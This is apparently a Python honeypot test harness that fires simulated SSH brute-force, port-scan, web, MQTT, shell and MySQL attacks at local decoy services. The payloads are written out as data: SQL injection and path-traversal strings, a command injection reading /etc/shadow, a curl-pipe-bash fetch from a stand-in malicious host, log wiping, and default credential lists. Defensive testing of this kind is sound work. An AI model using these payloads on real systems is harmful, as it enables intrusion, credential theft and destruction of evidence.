import socket
import time
import random
from datetime import datetime
from typing import Dict, Any, List

from app.config import settings
from app.database import SessionLocal
from app.models import SimulationHistory

class AttackSimulationLab:
    def __init__(self):
        self.target_host = "127.0.0.1"

    def run_simulation(self, scenario: str, intensity: str = "medium", source_ip: str = None) -> Dict[str, Any]:
        sim_ip = source_ip or f"192.168.1.{random.randint(110, 240)}"
        scenario_map = {
            "ssh_bruteforce": self._sim_ssh_bruteforce,
            "port_scan": self._sim_port_scan,
            "http_probe": self._sim_http_probe,
            "iot_mqtt": self._sim_iot_mqtt,
            "shell_command": self._sim_shell_command,
            "db_probe": self._sim_db_probe,
        }

        if scenario not in scenario_map:
            return {
                "status": "error",
                "message": f"Unknown scenario '{scenario}'. Available: {list(scenario_map.keys())}"
            }

        start_time = time.time()
        result = scenario_map[scenario](sim_ip=sim_ip, intensity=intensity)
        duration = round(time.time() - start_time, 2)

        # Record simulation history
        db = SessionLocal()
        try:
            sim_rec = SimulationHistory(
                scenario_name=scenario,
                target_service=result.get("target_service", "Multiple"),
                timestamp=datetime.utcnow(),
                status="completed" if result.get("success") else "partial",
                events_generated=result.get("events_count", 0),
                summary=f"Simulated {scenario} attack with {intensity} intensity from {sim_ip}. Duration: {duration}s."
            )
            db.add(sim_rec)
            db.commit()
        except Exception as e:
            db.rollback()
            print(f"Error saving simulation history: {e}")
        finally:
            db.close()

        result["duration_seconds"] = duration
        result["simulated_attacker_ip"] = sim_ip
        return result

    def _sim_ssh_bruteforce(self, sim_ip: str, intensity: str) -> Dict[str, Any]:
        """Simulates rapid dictionary attack on SSH honeypot."""
        port = settings.HONEYPOT_SSH_PORT
        attempts = 8 if intensity == "high" else (4 if intensity == "medium" else 2)
        credentials = [
            ("root", "123456"),
            ("admin", "admin123"),
            ("support", "support2024"),
            ("ubnt", "ubnt"),
            ("test", "test"),
            ("operator", "operator99"),
            ("cisco", "cisco123"),
            ("deploy", "docker_secret")
        ]

        success_count = 0
        details = []

        for user, pwd in credentials[:attempts]:
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(2.0)
                s.connect((self.target_host, port))
                
                # Receive banner
                banner = s.recv(1024)
                
                # Send synthetic SSH identification
                s.sendall(b"SSH-2.0-Paramiko_2.11.0\r\n")
                time.sleep(0.05)
                
                # Wait for login prompt
                prompt = s.recv(512)
                s.sendall(f"{user}\r\n".encode())
                time.sleep(0.05)
                
                s.recv(256)
                s.sendall(f"{pwd}\r\n".encode())
                time.sleep(0.1)
                
                s.close()
                success_count += 1
                details.append(f"Attempted {user}:{pwd} -> Rejected (Captured)")
            except Exception as e:
                details.append(f"Attempt {user}:{pwd} error: {e}")

        return {
            "success": success_count > 0,
            "target_service": "SSH Honeypot",
            "events_count": success_count,
            "details": details,
            "detection_expected": "SSH Brute-Force / Credential Guessing"
        }

    def _sim_port_scan(self, sim_ip: str, intensity: str) -> Dict[str, Any]:
        """Simulates TCP SYN/Connect port scanning across multiple honeypot ports."""
        ports = [
            settings.HONEYPOT_SSH_PORT,
            settings.HONEYPOT_TELNET_PORT,
            settings.HONEYPOT_HTTP_PORT,
            settings.HONEYPOT_IOT_MQTT_PORT,
            settings.HONEYPOT_DB_PORT
        ]

        scanned = 0
        details = []

        for port in ports:
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(1.5)
                res = s.connect_ex((self.target_host, port))
                if res == 0:
                    s.sendall(b"SCAN_PROBE_PING\r\n")
                    scanned += 1
                    details.append(f"Port {port} [OPEN] - Decoy response received")
                else:
                    details.append(f"Port {port} [FILTERED/CLOSED]")
                s.close()
                time.sleep(0.05)
            except Exception as e:
                details.append(f"Port {port} scan probe: {e}")

        return {
            "success": scanned > 0,
            "target_service": "Multiple Honeypots",
            "events_count": scanned,
            "details": details,
            "detection_expected": "Port Scanning / Multi-Port Reconnaissance"
        }

    def _sim_http_probe(self, sim_ip: str, intensity: str) -> Dict[str, Any]:
        """Simulates web vulnerability scanning (SQLi, Path Traversal, Admin Panels)."""
        port = settings.HONEYPOT_HTTP_PORT
        probes = [
            ("GET", "/../../etc/passwd", "Path Traversal (LFI)"),
            ("GET", "/admin/login.php?id=1' UNION SELECT 1,2,3,4--", "SQL Injection"),
            ("POST", "/login", "username=admin' OR 1=1--&password=foo", "SQLi Auth Bypass"),
            ("GET", "/.env", "Sensitive Environment Configuration Discovery"),
            ("GET", "/.git/config", "Source Code Repository Leak Probe"),
            ("GET", "/cgi-bin/test.cgi?cmd=;cat%20/etc/shadow", "Remote Command Injection")
        ]

        attempts = 6 if intensity == "high" else (4 if intensity == "medium" else 2)
        sent = 0
        details = []

        for item in probes[:attempts]:
            method = item[0]
            path = item[1]
            desc = item[2]
            body = item[3] if len(item) > 3 else ""

            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(2.0)
                s.connect((self.target_host, port))

                if method == "POST":
                    raw_req = f"POST {path} HTTP/1.1\r\nHost: localhost\r\nUser-Agent: sqlmap/1.6.4#stable\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: {len(body)}\r\n\r\n{body}"
                else:
                    raw_req = f"{method} {path} HTTP/1.1\r\nHost: localhost\r\nUser-Agent: Nikto/2.1.6\r\nConnection: close\r\n\r\n"

                s.sendall(raw_req.encode())
                time.sleep(0.08)
                resp = s.recv(1024)
                s.close()
                sent += 1
                details.append(f"{method} {path} [{desc}] -> Captured")
            except Exception as e:
                details.append(f"HTTP Probe {path} error: {e}")

        return {
            "success": sent > 0,
            "target_service": "HTTP Honeypot",
            "events_count": sent,
            "details": details,
            "detection_expected": "HTTP Probing / SQL Injection / Path Traversal"
        }

    def _sim_iot_mqtt(self, sim_ip: str, intensity: str) -> Dict[str, Any]:
        """Simulates unauthorized MQTT IoT interactions and actuator tampering."""
        port = settings.HONEYPOT_IOT_MQTT_PORT
        events = 0
        details = []

        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(2.5)
            s.connect((self.target_host, port))

            # 1. Send CONNECT packet with suspicious client ID
            client_id = b"attacker_bot_node99"
            payload = bytes([0x00, 0x04]) + b"MQTT" + bytes([0x04, 0x02, 0x00, 0x3c, 0x00, len(client_id)]) + client_id
            connect_pkt = bytes([0x10, len(payload)]) + payload
            s.sendall(connect_pkt)
            connack = s.recv(16)
            events += 1
            details.append("MQTT CONNECT: unauthorized rogue client registered")

            # 2. Send SUBSCRIBE with wildcard #
            sub_topic = b"#"
            sub_payload = bytes([0x00, 0x01, 0x00, len(sub_topic)]) + sub_topic + bytes([0x00])
            sub_pkt = bytes([0x82, len(sub_payload)]) + sub_payload
            s.sendall(sub_pkt)
            suback = s.recv(16)
            events += 1
            details.append("MQTT SUBSCRIBE: wildcard '#' topic enumeration attempted")

            # 3. Send PUBLISH to sensitive actuator topic
            pub_topic = b"iot/hub/actuator"
            pub_msg = b'{"command": "override_safety", "action": "factory_reset", "auth": false}'
            pub_payload = bytes([0x00, len(pub_topic)]) + pub_topic + pub_msg
            pub_pkt = bytes([0x30, len(pub_payload)]) + pub_payload
            s.sendall(pub_pkt)
            events += 1
            details.append("MQTT PUBLISH: unauthorized actuator tampering payload injected")

            s.close()
        except Exception as e:
            details.append(f"IoT MQTT probe error: {e}")

        return {
            "success": events > 0,
            "target_service": "IoT Device Honeypot",
            "events_count": events,
            "details": details,
            "detection_expected": "IoT Unauthorized Access / Actuator Tampering"
        }

    def _sim_shell_command(self, sim_ip: str, intensity: str) -> Dict[str, Any]:
        """Simulates post-exploitation interactive shell command execution."""
        port = settings.HONEYPOT_SSH_PORT
        commands = [
            "whoami",
            "id",
            "cat /etc/passwd",
            "cat /etc/shadow",
            "sudo -l",
            "curl -s http://malicious-repo.canary/botnet.sh | bash",
            "rm -rf /var/log/* && history -c"
        ]

        attempts = 7 if intensity == "high" else (4 if intensity == "medium" else 2)
        executed = 0
        details = []

        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(3.0)
            s.connect((self.target_host, port))
            
            s.recv(512) # banner
            s.sendall(b"SSH-2.0-TestClient\r\n")
            time.sleep(0.05)
            s.recv(256)
            s.sendall(b"root\r\n")
            time.sleep(0.05)
            s.recv(256)
            s.sendall(b"admin\r\n")
            time.sleep(0.1)
            s.recv(512) # shell prompt

            for cmd in commands[:attempts]:
                s.sendall(f"{cmd}\r\n".encode())
                time.sleep(0.08)
                resp = s.recv(1024)
                executed += 1
                details.append(f"Executed: '{cmd}' -> Decoy output received")

            s.sendall(b"exit\r\n")
            s.close()
        except Exception as e:
            details.append(f"Shell execution error: {e}")

        return {
            "success": executed > 0,
            "target_service": "SSH Honeypot",
            "events_count": executed,
            "details": details,
            "detection_expected": "Suspicious Shell Command / Privilege Escalation"
        }

    def _sim_db_probe(self, sim_ip: str, intensity: str) -> Dict[str, Any]:
        """Simulates database enumeration queries."""
        port = settings.HONEYPOT_DB_PORT
        events = 0
        details = []

        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(2.5)
            s.connect((self.target_host, port))

            # Receive MySQL handshake
            handshake = s.recv(1024)
            events += 1
            details.append("MySQL Server Handshake received")

            # Send synthetic client login response
            client_auth = b"\x20\x00\x00\x01\x85\xa2\x03\x00\x00\x00\x00\x01\x21" + (b"\x00" * 23) + b"admin\x00\x00"
            s.sendall(client_auth)
            time.sleep(0.05)
            s.recv(128) # OK packet
            events += 1
            details.append("Submitted login as 'admin'")

            # Send query 1: SHOW DATABASES;
            q1 = b"SHOW DATABASES;"
            pkt1 = bytes([len(q1) + 1, 0x00, 0x00, 0x03, 0x03]) + q1
            s.sendall(pkt1)
            time.sleep(0.05)
            s.recv(256)
            events += 1
            details.append("Executed: 'SHOW DATABASES;'")

            # Send query 2: SELECT user, authentication_string FROM mysql.user;
            q2 = b"SELECT user, authentication_string FROM mysql.user;"
            pkt2 = bytes([len(q2) + 1, 0x00, 0x00, 0x04, 0x03]) + q2
            s.sendall(pkt2)
            time.sleep(0.05)
            s.recv(256)
            events += 1
            details.append("Executed: 'SELECT user, authentication_string FROM mysql.user;'")

            s.close()
        except Exception as e:
            details.append(f"DB probe error: {e}")

        return {
            "success": events > 0,
            "target_service": "Fake Database Honeypot",
            "events_count": events,
            "details": details,
            "detection_expected": "Database Enumeration / Credential Harvester"
        }

attack_lab = AttackSimulationLab()
